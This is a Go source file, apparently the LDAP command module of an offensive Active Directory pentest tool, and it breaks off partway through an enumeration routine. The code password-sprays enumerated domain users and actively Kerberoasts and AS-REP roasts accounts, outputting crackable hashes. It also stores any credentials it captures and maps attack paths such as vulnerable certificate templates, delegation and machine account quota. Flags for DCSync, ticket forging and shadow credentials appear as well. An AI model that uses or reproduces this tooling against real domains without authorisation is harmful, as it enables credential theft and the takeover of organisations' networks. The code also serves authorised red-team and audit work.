package root

import (
	"crypto/tls"
	"encoding/binary"
	"encoding/hex"
	"errors"
	"fmt"
	"net"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"
	"unicode/utf16"

	gldap "github.com/go-ldap/ldap/v3"
	"golang.org/x/crypto/md4"

	"github.com/0xbbuddha/GoFenrir/core"
	"github.com/0xbbuddha/GoFenrir/core/db"
	ldapacl "github.com/0xbbuddha/GoFenrir/modules/ldap/acl"
	ldapadcs "github.com/0xbbuddha/GoFenrir/modules/ldap/adcs"
	ldapcreds "github.com/0xbbuddha/GoFenrir/modules/ldap/credentials"
	ldapenum "github.com/0xbbuddha/GoFenrir/modules/ldap/enumeration"
	ldapkrb "github.com/0xbbuddha/GoFenrir/modules/ldap/kerberos"
	ldappriv "github.com/0xbbuddha/GoFenrir/modules/ldap/privilege"
	"github.com/0xbbuddha/GoFenrir/protocols/ldap"
	"github.com/spf13/cobra"
)

var (
	ldapTarget   string
	ldapUsername string
	ldapPassword string
	ldapHash     string
	ldapDomain   string
	ldapTLS      bool
	ldapPort     int

	ldapEnumUsers            bool
	ldapExportUsers          string
	ldapSprayUsers           string
	ldapRoastOut             string
	ldapEnumGroups           bool
	ldapEnumDCs              bool
	ldapEnumKerberoast       bool
	ldapEnumASREP            bool
	ldapEnumAdmins           bool
	ldapEnumComputers        bool
	ldapDNSDump              bool
	ldapDNSOut               string
	ldapUserDesc             bool
	ldapQuery                string
	ldapQueryAttrs           string
	ldapEnumPwdPolicy        bool
	ldapEnumTrusts           bool
	ldapEnumGPOs             bool
	ldapEnumOUs              bool
	ldapEnumUnconstrainedDel bool
	ldapEnumConstrainedDel   bool
	ldapEnumRBCD             bool
	ldapEnumADCS             bool
	ldapEnumShadowCreds      bool
	ldapEnumWeakAccounts     bool
	ldapEnumDomainInfo       bool
	ldapEnumMAQ              bool
	ldapEnumPrivilegedGroups bool
	ldapEnumAdminCount       bool
	ldapEnumLAPS             bool
	ldapEnumGMSA             bool
	ldapEnumPSO              bool
	ldapEnumACEs             bool
	ldapNoBanner             bool
	ldapOneline              bool
	ldapListModules          bool
	ldapModGroup             string
	ldapRunModules           []string
	ldapPasswordSpray        bool
	ldapNoBruteforce         bool
	ldapFromDB               bool
	ldapTargetsFromDB        bool
	ldapContinueOnSuccess    bool
	ldapLockoutThreshold     int
	ldapDCSync               string
	ldapShadowCredsAdd       string

	ldapKerberos bool
	ldapAESKey   string
	ldapCCache   string
	ldapKirbi    string
	ldapKeytab   string

	ldapS4U         string
	ldapImpersonate string
	ldapGolden      bool
	ldapSilver      string
	ldapDiamond     bool
	ldapSapphire    bool
	ldapForgeKey    string
	ldapForgeSID    string
	ldapForgeRID    uint32
	ldapForgeEType  int
	ldapOutBase     string
)

// forgeOutBase returns the base filename for exported tickets (--out, or the
// impersonated account name).
func forgeOutBase() string {
	if ldapOutBase != "" {
		return ldapOutBase
	}
	if ldapImpersonate != "" {
		return ldapImpersonate
	}
	return "ticket"
}

// newLDAPSession builds an LDAP session honouring the Kerberos flags when set.
func newLDAPSession(host string, port int, domain, username, password, hash string, useTLS bool) (*ldap.Session, error) {
	if ldapKerberos {
		return ldap.NewKerberosSession(host, port, domain, username, password, hash, useTLS,
			ldap.KerberosAuth{AESKey: ldapAESKey, CCache: ldapCCache, Kirbi: ldapKirbi, Keytab: ldapKeytab})
	}
	// A cleartext simple bind is refused over plain LDAP, so authenticate with
	// NTLM instead: derive the NT hash from the password. Over TLS the
	// encrypted simple bind is fine and the password is kept.
	if !useTLS && password != "" && hash == "" {
		hash = ntHash(password)
		password = ""
	}
	return ldap.NewSession(host, port, domain, username, password, hash, useTLS)
}

// ntHash returns the NT hash (MD4 of the UTF-16LE password) as hex.
func ntHash(password string) string {
	u := utf16.Encode([]rune(password))
	b := make([]byte, 2*len(u))
	for i, r := range u {
		binary.LittleEndian.PutUint16(b[i*2:], r)
	}
	h := md4.New()
	h.Write(b)
	return hex.EncodeToString(h.Sum(nil))
}

// discoverLDAPIdentity reads the DC's rootDSE over an anonymous bind and returns
// the short server name (from dnsHostName) and the AD domain (from
// defaultNamingContext). Empty strings on any failure, so the caller
// falls back to whatever -d gave.
func discoverLDAPIdentity(target string, port int) (name, domain string) {
	sess, err := ldap.NewSession(target, port, "", "", "", "", ldapTLS)
	if err != nil {
		return "", ""
	}
	if err := sess.Connect(); err != nil {
		return "", ""
	}
	defer sess.Close()
	rootDSE, err := sess.LdapSession.GetRootDSE()
	if err != nil {
		return "", ""
	}
	domain = domainFromDN(rootDSE.GetAttributeValue("defaultNamingContext"))
	if h := rootDSE.GetAttributeValue("dnsHostName"); h != "" {
		if i := strings.IndexByte(h, '.'); i > 0 {
			name = strings.ToUpper(h[:i])
		} else {
			name = strings.ToUpper(h)
		}
	}
	return name, domain
}

// ldapBannerLine folds the host facts into one compact line (used with
// --oneline), separated by a dim pipe, mirroring smb's banner.
func ldapBannerLine(name, domain, signing, cb string) string {
	parts := []string{fmt.Sprintf("%s%s%s", core.ColorBlue, name, core.ColorReset), domain}
	if signing != "" {
		parts = append(parts, "signing:"+signing)
	}
	if cb != "" {
		parts = append(parts, "channel binding:"+cb)
	}
	sep := fmt.Sprintf("%s │ %s", core.ColorGray, core.ColorReset)
	return strings.Join(parts, sep)
}

// probeLDAPSecurity reports the DC's LDAP signing and channel-binding posture,
// with valid credentials.
//
// Signing: an unsigned NTLM bind on a cleartext LDAP port. Accepted => "None"
// (not enforced); rejected with strongerAuthRequired (code 8) => "Required".
//
// Channel binding (CBT): an NTLM bind over LDAPS (636) with no channel-binding
// token. Accepted => "Never" (not enforced); rejected (creds are valid) =>
// "Required". No reachable LDAPS => "No TLS cert".
func probeLDAPSecurity(host string, port int, domain, username, password, hash string, useTLS bool) (signing, channelBinding string) {
	signing, channelBinding = "unknown", "unknown"
	if username == "" || (password == "" && hash == "") {
		return
	}

	if conn, err := gldap.DialURL(fmt.Sprintf("ldap://%s:%d", host, port), gldap.DialWithDialer(&net.Dialer{Timeout: 5 * time.Second})); err == nil {
		berr := ntBind(conn, domain, username, password, hash)
		conn.Close()
		var lerr *gldap.Error
		switch {
		case berr == nil:
			signing = "None"
		case errors.As(berr, &lerr) && lerr.ResultCode == gldap.LDAPResultStrongAuthRequired:
			signing = "Required"
		}
	}

	channelBinding = "No TLS cert"
	if conn, err := gldap.DialURL(fmt.Sprintf("ldaps://%s:636", host),
		gldap.DialWithTLSConfig(&tls.Config{InsecureSkipVerify: true}),
		gldap.DialWithDialer(&net.Dialer{Timeout: 5 * time.Second})); err == nil {
		if ntBind(conn, domain, username, password, hash) == nil {
			channelBinding = "Never"
		} else {
			channelBinding = "Required"
		}
		conn.Close()
	}
	return
}

// ntBind does an NTLM bind on conn with a password or (stripping any LM prefix)
// an NT hash. No channel-binding token is sent, by design (CBT probe).
func ntBind(conn *gldap.Conn, domain, username, password, hash string) error {
	if hash != "" {
		nt := hash
		if i := strings.LastIndex(nt, ":"); i != -1 {
			nt = nt[i+1:]
		}
		return conn.NTLMBindWithHash(domain, username, nt)
	}
	return conn.NTLMBind(domain, username, password)
}

// domainFromDN turns "DC=north,DC=sevenkingdoms,DC=local" into
// "north.sevenkingdoms.local".
func domainFromDN(dn string) string {
	var parts []string
	for _, rdn := range strings.Split(dn, ",") {
		rdn = strings.TrimSpace(rdn)
		if len(rdn) > 3 && strings.EqualFold(rdn[:3], "dc=") {
			parts = append(parts, rdn[3:])
		}
	}
	return strings.Join(parts, ".")
}

// sprayLDAPFromEnum enumerates domain users over the authenticated session, then
// password-sprays them over LDAP with the --spray-users wordlist, reusing the
// shared spray handling (stop per user on success, stats, --out-valid/--jsonl).
// Disabled accounts are skipped. Non-Kerberos binds only (one secret per user).
func sprayLDAPFromEnum(out *core.OutputBuffer, target string, port int, session *ldap.Session) {
	users, err := ldapenum.EnumUsers(session)
	if err != nil {
		out.Failure(fmt.Sprintf("[Spray] %s", core.FriendlyError(err)))
		return
	}
	passwords, err := core.ReadWordlist(ldapSprayUsers)
	if err != nil {
		out.Failure(fmt.Sprintf("[Spray] %s", core.FriendlyError(err)))
		return
	}
	var jobs []core.Job
	for _, u := range users {
		if !u.IsEnabled() {
			continue
		}
		for _, p := range passwords {
			jobs = append(jobs, core.Job{Target: target, Cred: core.Credential{Username: u.SAMAccountName, Password: p}})
		}
	}
	out.Section(fmt.Sprintf("LDAP spray of enumerated users (%d attempts)", len(jobs)), len(jobs))
	out.Flush()

	stats := &core.SprayStats{}
	found := core.NewSuccessSet()
	core.RunConcurrent(jobs, Threads, func(j core.Job) {
		o := &core.OutputBuffer{}
		if found.Found(j.Target, j.Cred.Username) {
			return
		}
		sess, err := newLDAPSession(j.Target, port, ldapDomain, j.Cred.Username, j.Cred.Password, "", ldapTLS)
		if err == nil {
			err = sess.Connect()
			if err == nil {
				sess.Close()
			}
		}
		handleSprayResult(o, stats, found, "ldap", j, ldapDomain, err)
		o.Flush()
	})
	if !JSONL {
		core.Info(stats.Line())
	}
}

var ldapCmd = &cobra.Command{
	Use:   "ldap [target...]",
	Short: "Interact with LDAP/LDAPS",
	Run:   runLDAP,
}

func runLDAP(cmd *cobra.Command, args []string) {
	if ldapListModules {
		listLDAPModules()
		return
	}
	runMods, err := selectLDAPModules(ldapRunModules)
	if err != nil {
		core.Failure(err.Error())
		os.Exit(1)
	}

	// With an action flag (enum/attack/module), compact the host banner to one
	// line so the results stay readable; a bare connection keeps the tree.
	if hasActionFlag(cmd) {
		ldapOneline = true
	}

	proto := "LDAP"
	if ldapTLS {
		proto = "LDAPS"
	}

	doDCSync := cmd.Flags().Changed("dcsync")

	// Any Kerberos material implies Kerberos authentication.
	if ldapAESKey != "" || ldapCCache != "" || ldapKirbi != "" || ldapKeytab != "" {
		ldapKerberos = true
	}
	// With -k but no explicit ticket/key, fall back to $KRB5CCNAME.
	if ldapKerberos && ldapCCache == "" && ldapKirbi == "" && ldapKeytab == "" && ldapAESKey == "" {
		ldapCCache = os.Getenv("KRB5CCNAME")
	}

	targets, err := resolveTargets(ldapTarget, args, ldapTargetsFromDB)
	if err != nil {
		core.Failure(err.Error())
		os.Exit(1)
	}

	defer db.Close()
	initLoot()

	// --from-db: reuse a stored secret for -u when no -p/-H is given.
	if ldapFromDB && ldapUsername != "" && ldapPassword == "" && ldapHash == "" {
		if secret, isHash, ok := db.LookupSecret(ldapDomain, ldapUsername); ok {
			kind := "password"
			if isHash {
				ldapHash, kind = secret, "hash"
			} else {
				ldapPassword = secret
			}
			core.Info(fmt.Sprintf("[LDAP] reusing stored %s for %s", kind, ldapUsername))
		} else {
			core.Failure(fmt.Sprintf("[LDAP] --from-db: no stored credential for %s", ldapUsername))
			os.Exit(1)
		}
	}

	creds, err := core.ParseCredentials(ldapUsername, ldapPassword, ldapHash, ldapNoBruteforce)
	if err != nil {
		core.Failure(err.Error())
		os.Exit(1)
	}

	jobs := make([]core.Job, 0, len(targets)*len(creds))
	for _, target := range targets {
		for _, cred := range creds {
			jobs = append(jobs, core.Job{Target: target, Cred: cred})
		}
	}

	effectivePort := ldapPort
	if ldapTLS && ldapPort == 389 {
		effectivePort = 636
	}

	// The NTLM bind needs a realm, so when -d is omitted read the domain from
	// the DC's rootDSE once (anonymous). Per-target host name and signing are
	// probed inside the worker below so a sweep labels each host correctly.
	if ldapDomain == "" && !ldapKerberos && len(targets) > 0 {
		if _, d := discoverLDAPIdentity(targets[0], effectivePort); d != "" {
			ldapDomain = d
			core.Verbose(fmt.Sprintf("[LDAP] domain auto-detected from rootDSE: %s", d))
		}
	}
	// The signing probe must use a cleartext LDAP port; over --tls fall back to
	// the standard 389.
	signingPort := ldapPort
	if ldapTLS {
		signingPort = 389
	}

	// PKINIT: authenticate with a certificate to get a TGT, written to a ccache
	// that the normal Kerberos path then uses (pass-the-ticket).
	if ldapCertPath != "" {
		if ldapUsername == "" || ldapDomain == "" || len(targets) == 0 {
			core.Failure("--cert needs -u and a resolvable domain (-d or auto-detected) and a target")
			os.Exit(1)
		}
		ccPath := filepath.Join(os.TempDir(), fmt.Sprintf("gf_pkinit_%s.ccache", ldapUsername))
		if err := ldapkrb.PKINITToCCache(ldapCertPath, ldapKeyPath, ldapDomain, ldapUsername, targets[0], ccPath); err != nil {
			core.Failure(fmt.Sprintf("[PKINIT] %s", err.Error()))
			os.Exit(1)
		}
		ldapCCache = ccPath
		ldapKerberos = true
		core.Verbose(fmt.Sprintf("[PKINIT] TGT obtained via certificate -> %s", ccPath))
	}

	if ldapPasswordSpray {
		var found *core.SuccessSet
		if !ldapContinueOnSuccess {
			found = core.NewSuccessSet()
		}
		var lockout *core.AttemptCounter
		maxAttempts := 0
		if ldapLockoutThreshold > 0 {
			lockout = core.NewAttemptCounter()
			maxAttempts = ldapLockoutThreshold - 1 // keep one attempt in reserve
		}
		stats := &core.SprayStats{}
		core.RunConcurrent(jobs, Threads, func(job core.Job) {
			out := &core.OutputBuffer{}
			if found != nil && found.Found(job.Target, job.Cred.Username) {
				return
			}
			if lockout != nil {
				allowed, firstReject := lockout.Allow(job.Target, job.Cred.Username, maxAttempts)
				if !allowed {
					if firstReject {
						out.TreeEntryColored(fmt.Sprintf("%-30s skipped: lockout guard (threshold %d)", job.Cred.Username, ldapLockoutThreshold), core.ColorYellow, false)
						out.Flush()
					}
					return
				}
			}
			sess, err := newLDAPSession(job.Target, effectivePort, ldapDomain, job.Cred.Username, job.Cred.Password, job.Cred.Hash, ldapTLS)
			if err == nil {
				err = sess.Connect()
				if err == nil {
					sess.Close()
				}
			}
			handleSprayResult(out, stats, found, "ldap", job, ldapDomain, err)
			out.Flush()
		})
		if !JSONL {
			core.Info(stats.Line())
		}
		return
	}

	core.RunConcurrent(jobs, Threads, func(job core.Job) {
		out := &core.OutputBuffer{}

		secret := job.Cred.Password
		if job.Cred.Hash != "" {
			secret = job.Cred.Hash
		}
		// Per-target identity + signing so a sweep labels each host correctly.
		hostname, _ := discoverLDAPIdentity(job.Target, effectivePort)
		var signing, cb string
		if !ldapKerberos {
			signing, cb = probeLDAPSecurity(job.Target, signingPort, ldapDomain, job.Cred.Username, job.Cred.Password, job.Cred.Hash, ldapTLS)
		}

		session, err := newLDAPSession(job.Target, effectivePort, ldapDomain, job.Cred.Username, job.Cred.Password, job.Cred.Hash, ldapTLS)
		if err != nil {
			out.Raw(core.StatusLine(proto, job.Target, effectivePort, hostname,
				fmt.Sprintf("%s[-]%s %s\\%s:%s %s", core.ColorRed, core.ColorReset, ldapDomain, job.Cred.Username, secret, err.Error())))
			out.Flush()
			return
		}

		if err := session.Connect(); err != nil {
			_, reason := core.ClassifyAuthError(err)
			out.Raw(core.StatusLine(proto, job.Target, effectivePort, hostname,
				fmt.Sprintf("%s[-]%s %s\\%s:%s %s", core.ColorRed, core.ColorReset, ldapDomain, job.Cred.Username, secret, reason)))
			out.Flush()
			return
		}
		defer session.Close()

		authBody := fmt.Sprintf("%s[+]%s %s\\%s:%s", core.ColorGreen, core.ColorReset, ldapDomain, job.Cred.Username, secret)
		if ldapOneline && !ldapNoBanner {
			authBody += "  " + ldapBannerLine(hostname, ldapDomain, signing, cb)
		}
		out.Raw(core.StatusLine(proto, job.Target, effectivePort, hostname, authBody))

		db.AddHost(db.Host{IP: job.Target, Name: hostname, Domain: ldapDomain, Signing: signing})
		db.AddCred(db.Cred{Domain: ldapDomain, Username: job.Cred.Username, Secret: secret, IsHash: job.Cred.Hash != ""})

		if !ldapNoBanner && !ldapOneline {
			// Same tree layout as smb's host banner.
			type detail struct{ label, value string }
			details := []detail{{"Name", hostname}, {"Domain", ldapDomain}}
			if signing != "" {
				details = append(details, detail{"Signing", signing})
			}
			if cb != "" {
				details = append(details, detail{"Channel binding", cb})
			}
			out.Section(fmt.Sprintf("Host - %s", job.Target), 1)
			for i, d := range details {
				out.TreeDetail(d.label, d.value, i == len(details)-1)
			}
		}

		if ldapEnumUsers || ldapExportUsers != "" {
			users, err := ldapenum.EnumUsers(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("Users", len(users))
				for i, u := range users {
					color := core.ColorGreen
					label := u.SAMAccountName
					if !u.IsEnabled() {
						color = core.ColorRed
						label += " (disabled)"
					}
					out.TreeEntryColored(label, color, i == len(users)-1)
				}
				if ldapExportUsers != "" {
					names := make([]string, len(users))
					for i, u := range users {
						names[i] = u.SAMAccountName
					}
					if err := core.AppendLinesToFile(ldapExportUsers, names); err != nil {
						out.Failure(core.FriendlyError(err))
					}
				}
			}
		}

		if ldapSprayUsers != "" {
			sprayLDAPFromEnum(out, job.Target, effectivePort, session)
		}

		if ldapEnumGroups {
			groups, err := ldapenum.EnumGroups(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("Groups", len(groups))
				for i, g := range groups {
					out.TreeEntry(fmt.Sprintf("%s (%d member(s))", g.Name, len(g.Members)), i == len(groups)-1)
				}
			}
		}

		if ldapEnumDCs {
			dcs, err := ldapenum.EnumDCs(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("Domain Controllers", len(dcs))
				for i, dc := range dcs {
					label := dc.Hostname
					if dc.ReadOnly {
						label += " (RODC)"
					}
					out.TreeEntry(label, i == len(dcs)-1)
				}
			}
		}

		if ldapEnumKerberoast {
			accounts, err := ldapkrb.EnumKerberoastable(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("Kerberoastable Accounts", len(accounts))
				for i, a := range accounts {
					last := i == len(accounts)-1
					out.TreeEntryColored(a.SAMAccountName, core.ColorYellow, last)
					for j, spn := range a.SPNs {
						out.TreeDetail("SPN", spn, j == len(a.SPNs)-1)
					}
				}
				hashes, err := ldapkrb.KerberoastActive(accounts, job.Cred.Username, job.Cred.Password, ldapDomain, job.Target)
				if err != nil {
					out.Failure(fmt.Sprintf("[Kerberoast] %s", core.FriendlyError(err)))
				} else if len(hashes) > 0 {
					out.Section("TGS Hashes (hashcat)", len(hashes))
					lines := make([]string, len(hashes))
					for i, h := range hashes {
						out.TreeEntryColored(h.Hash, core.ColorYellow, i == len(hashes)-1)
						lines[i] = h.Hash
					}
					if ldapRoastOut != "" {
						if err := core.AppendLinesToFile(ldapRoastOut, lines); err != nil {
							out.Failure(core.FriendlyError(err))
						}
					}
				}
			}
		}

		if ldapEnumASREP {
			accounts, err := ldapkrb.EnumASREPRoastable(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("AS-REP Roastable Accounts", len(accounts))
				for i, a := range accounts {
					out.TreeEntryColored(a.SAMAccountName, core.ColorYellow, i == len(accounts)-1)
				}
				if hashes := ldapkrb.ASREPRoastActive(accounts, ldapDomain, job.Target); len(hashes) > 0 {
					out.Section("AS-REP Hashes (hashcat)", len(hashes))
					lines := make([]string, len(hashes))
					for i, h := range hashes {
						out.TreeEntryColored(h.Hash, core.ColorYellow, i == len(hashes)-1)
						lines[i] = h.Hash
					}
					if ldapRoastOut != "" {
						if err := core.AppendLinesToFile(ldapRoastOut, lines); err != nil {
							out.Failure(core.FriendlyError(err))
						}
					}
				}
			}
		}

		if ldapEnumAdmins {
			admins, err := ldappriv.EnumAdmins(session, ldapDomain)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("Domain Admins", len(admins))
				for i, a := range admins {
					out.TreeEntryColored(a.SAMAccountName, core.ColorRed, i == len(admins)-1)
				}
			}
		}

		if ldapEnumComputers {
			computers, err := ldapenum.EnumComputers(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("Computers", len(computers))
				for i, c := range computers {
					last := i == len(computers)-1
					label := c.Name
					if c.DNSHostname != "" {
						label = c.DNSHostname
					}
					out.TreeEntry(label, last)
					if c.OS != "" {
						out.TreeDetail("OS", fmt.Sprintf("%s %s", c.OS, c.OSVersion), true)
					}
				}
			}
		}

		if ldapDNSDump {
			records, err := ldapenum.EnumDNSRecords(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("DNS Records", len(records))
				var hostLines []string
				seenHost := map[string]bool{}
				for i, r := range records {
					last := i == len(records)-1
					fqdn := r.Name
					switch {
					case r.Name == "@" && r.Zone != "":
						fqdn = r.Zone
					case r.Zone != "":
						fqdn = r.Name + "." + r.Zone
					}
					val := r.Value
					if r.IsIP() {
						val = fmt.Sprintf("%s%s%s", core.ColorGreen, r.Value, core.ColorReset)
						line := r.Value + "\t" + fqdn
						if !seenHost[line] {
							seenHost[line] = true
							hostLines = append(hostLines, line)
						}
					}
					label := fmt.Sprintf("%-40s %-6s %s", fqdn, r.Type, val)
					out.TreeEntry(label, last)
				}
				if ldapDNSOut != "" {
					if err := os.WriteFile(ldapDNSOut, []byte(strings.Join(hostLines, "\n")+"\n"), 0o600); err != nil {
						out.Failure(fmt.Sprintf("[LDAP] DNS out: %s", err.Error()))
					} else {
						out.Success(fmt.Sprintf("[LDAP] wrote %d host->IP entries to %s", len(hostLines), ldapDNSOut))
					}
				}
			}
		}

		if ldapUserDesc {
			entries, err := ldapenum.EnumUserDescriptions(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("User Descriptions", len(entries))
				for i, e := range entries {
					last := i == len(entries)-1
					out.TreeEntry(e.SAMAccountName, last)
					out.TreeDetail("description", e.Description, true)
				}
			}
		}

		if ldapQuery != "" {
			var attrs []string
			if ldapQueryAttrs != "" {
				for _, a := range strings.Split(ldapQueryAttrs, ",") {
					if a = strings.TrimSpace(a); a != "" {
						attrs = append(attrs, a)
					}
				}
			}
			results, err := ldapenum.RawQuery(session, ldapQuery, attrs)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section(fmt.Sprintf("Query %s", ldapQuery), len(results))
				for i, r := range results {
					last := i == len(results)-1
					out.TreeEntry(r.DN, last)
					for name, vals := range r.Attrs {
						for _, v := range vals {
							out.TreeDetail(name, v, false)
						}
					}
				}
			}
		}

		if ldapEnumPwdPolicy {
			policy, err := ldappriv.GetPasswordPolicy(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("Password Policy", 1)
				complex := fmt.Sprintf("%sNo%s", core.ColorRed, core.ColorReset)
				if policy.PwdComplexity {
					complex = fmt.Sprintf("%sYes%s", core.ColorGreen, core.ColorReset)
				}
				out.TreeDetail("Min Length", policy.MinPwdLength, false)
				out.TreeDetail("History Length", policy.PwdHistoryLength, false)
				out.TreeDetail("Lockout Threshold", policy.LockoutThreshold, false)
				out.TreeDetail("Complexity", complex, true)
			}
		}

		if ldapEnumTrusts {
			trusts, err := ldapenum.EnumTrusts(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("Domain Trusts", len(trusts))
				for i, t := range trusts {
					last := i == len(trusts)-1
					out.TreeEntry(t.Name, last)
					out.TreeDetail("Type", t.TrustType, false)
					out.TreeDetail("Direction", t.Direction, true)
				}
			}
		}

		if ldapEnumGPOs {
			gpos, err := ldapenum.EnumGPOs(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("Group Policy Objects", len(gpos))
				for i, g := range gpos {
					last := i == len(gpos)-1
					out.TreeEntry(g.DisplayName, last)
					if g.FileSysPath != "" {
						out.TreeDetail("Path", g.FileSysPath, true)
					}
				}
			}
		}

		if ldapEnumOUs {
			ous, err := ldapenum.EnumOUs(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("Organizational Units", len(ous))
				for i, o := range ous {
					out.TreeEntry(o.DN, i == len(ous)-1)
				}
			}
		}

		if ldapEnumUnconstrainedDel {
			accounts, err := ldapkrb.EnumUnconstrainedDelegation(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("Unconstrained Delegation", len(accounts))
				for i, a := range accounts {
					label := fmt.Sprintf("%s (%s)", a.SAMAccountName, a.ObjectType)
					out.TreeEntryColored(label, core.ColorRed, i == len(accounts)-1)
				}
			}
		}

		if ldapEnumConstrainedDel {
			accounts, err := ldapkrb.EnumConstrainedDelegation(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("Constrained Delegation", len(accounts))
				for i, a := range accounts {
					last := i == len(accounts)-1
					label := a.SAMAccountName
					color := core.ColorBlue
					if a.ProtocolTransition {
						label += " [Protocol Transition]"
						color = core.ColorYellow
					}
					out.TreeEntryColored(label, color, last)
					for j, svc := range a.AllowedServices {
						out.TreeDetail("SPN", svc, j == len(a.AllowedServices)-1)
					}
				}
			}
		}

		if ldapEnumRBCD {
			entries, err := ldapacl.EnumRBCD(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("Resource-Based Constrained Delegation", len(entries))
				for i, e := range entries {
					label := fmt.Sprintf("%s (%s)", e.SAMAccountName, e.ObjectType)
					out.TreeEntryColored(label, core.ColorYellow, i == len(entries)-1)
				}
			}
		}

		if ldapEnumADCS {
			cas, templates, err := ldapadcs.EnumADCS(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("Certificate Authorities", len(cas))
				for i, ca := range cas {
					out.TreeEntryColored(fmt.Sprintf("%s (%s)", ca.Name, ca.DNSHostname), core.ColorBlue, i == len(cas)-1)
					for j, t := range ca.Templates {
						out.TreeDetail("Template", t, j == len(ca.Templates)-1)
					}
				}

				out.Section("ADCS Enabled Templates", len(templates))
				for i, t := range templates {
					last := i == len(templates)-1
					color := core.ColorBlue
					label := t.Name
					if t.IsESC1 {
						color = core.ColorRed
						label += " [ESC1]"
					} else if t.IsESC2 {
						color = core.ColorRed
						label += " [ESC2]"
					} else if t.IsESC3 {
						color = core.ColorYellow
						label += " [ESC3]"
					} else if t.IsESC4 {
						color = core.ColorRed
						label += " [ESC4]"
					} else if t.IsESC9 {
						color = core.ColorYellow
						label += " [ESC9]"
					}
					out.TreeEntryColored(label, color, last)
					for j, eku := range t.EKUs {
						out.TreeDetail("EKU", eku, j == len(t.EKUs)-1)
					}
				}

				var vulnTemplates []ldapadcs.TemplateEntry
				for _, t := range templates {
					if t.IsESC1 || t.IsESC2 || t.IsESC3 || t.IsESC4 || t.IsESC9 {
						vulnTemplates = append(vulnTemplates, t)
					}
				}
				if len(vulnTemplates) > 0 {
					out.Section("Vulnerable Templates (ESC1/ESC2/ESC3/ESC4/ESC9)", len(vulnTemplates))
					for i, t := range vulnTemplates {
						last := i == len(vulnTemplates)-1
						tag := ""
						color := core.ColorYellow
						if t.IsESC1 {
							tag = "[ESC1]"
							color = core.ColorRed
						} else if t.IsESC2 {
							tag = "[ESC2]"
							color = core.ColorRed
						} else if t.IsESC3 {
							tag = "[ESC3]"
						} else if t.IsESC4 {
							tag = "[ESC4]"
							color = core.ColorRed
						} else if t.IsESC9 {
							tag = "[ESC9]"
						}
						out.TreeEntryColored(fmt.Sprintf("%s %s", t.Name, tag), color, last)
						out.TreeDetail("DN", t.DN, false)
						for j, p := range t.ESC4Principals {
							out.TreeDetail("Write access", p, j == len(t.ESC4Principals)-1)
						}
					}
				}
			}
		}

		if ldapEnumShadowCreds {
			entries, err := ldapacl.EnumShadowCreds(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("Shadow Credentials", len(entries))
				for i, e := range entries {
					last := i == len(entries)-1
					label := fmt.Sprintf("%s (%s)", e.SAMAccountName, e.ObjectType)
					out.TreeEntryColored(label, core.ColorYellow, last)
					for j, k := range e.Keys {
						lastKey := j == len(e.Keys)-1
						out.TreeDetail("Key ID", k.Identifier, false)
						out.TreeDetail("Usage", k.Usage, false)
						out.TreeDetail("Source", k.Source, false)
						out.TreeDetail("Created", k.CreationTime, lastKey)
					}
				}
			}
		}

		if ldapEnumWeakAccounts {
			entries, err := ldappriv.EnumWeakAccounts(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("Weak Accounts", len(entries))
				for i, e := range entries {
					last := i == len(entries)-1
					out.TreeEntryColored(e.SAMAccountName, core.ColorYellow, last)
					for j, f := range e.Flags {
						out.TreeDetail("Flag", f, j == len(e.Flags)-1)
					}
				}
			}
		}

		if ldapEnumDomainInfo {
			info, err := ldapenum.GetDomainInfo(session, ldapDomain)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("Domain Information", 1)
				out.TreeDetail("DNS Name", info.DNSName, false)
				out.TreeDetail("NetBIOS", info.NetBIOSName, false)
				out.TreeDetail("SID", info.SID, false)
				out.TreeDetail("Functional Level", info.FunctionalLevel, false)
				out.TreeDetail("PDC", info.PDC, false)
				out.TreeDetail("DN", info.DN, false)
				for j, ns := range info.NamingContexts {
					out.TreeDetail("Naming Context", ns, false)
					_ = j
				}
				for j, dns := range info.DNSServers {
					out.TreeDetail("DNS Server", dns, j == len(info.DNSServers)-1)
				}
			}
		}

		if ldapEnumMAQ {
			maq, err := ldapenum.GetMachineAccountQuota(session)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("Machine Account Quota", 1)
				value := strconv.Itoa(maq.Quota)
				if maq.IsDefault {
					value += " (default, attribute unset)"
				}
				out.TreeDetail("ms-DS-MachineAccountQuota", value, false)
				if maq.Quota > 0 {
					note := fmt.Sprintf("%sany authenticated user can create up to %d machine account(s) (RBCD/noPac)%s",
						core.ColorRed, maq.Quota, core.ColorReset)
					out.TreeDetail("Note", note, true)
				} else {
					note := fmt.Sprintf("%susers cannot create machine accounts%s", core.ColorGreen, core.ColorReset)
					out.TreeDetail("Note", note, true)
				}
			}
		}

		if ldapEnumPrivilegedGroups {
			groups, err := ldappriv.EnumPrivilegedGroups(session, ldapDomain)
			if err != nil {
				out.Failure(core.FriendlyError(err))
			} else {
				out.Section("Privileged Groups", len(groups))
				for i, g := range groups {
					last := i == len(groups)-1
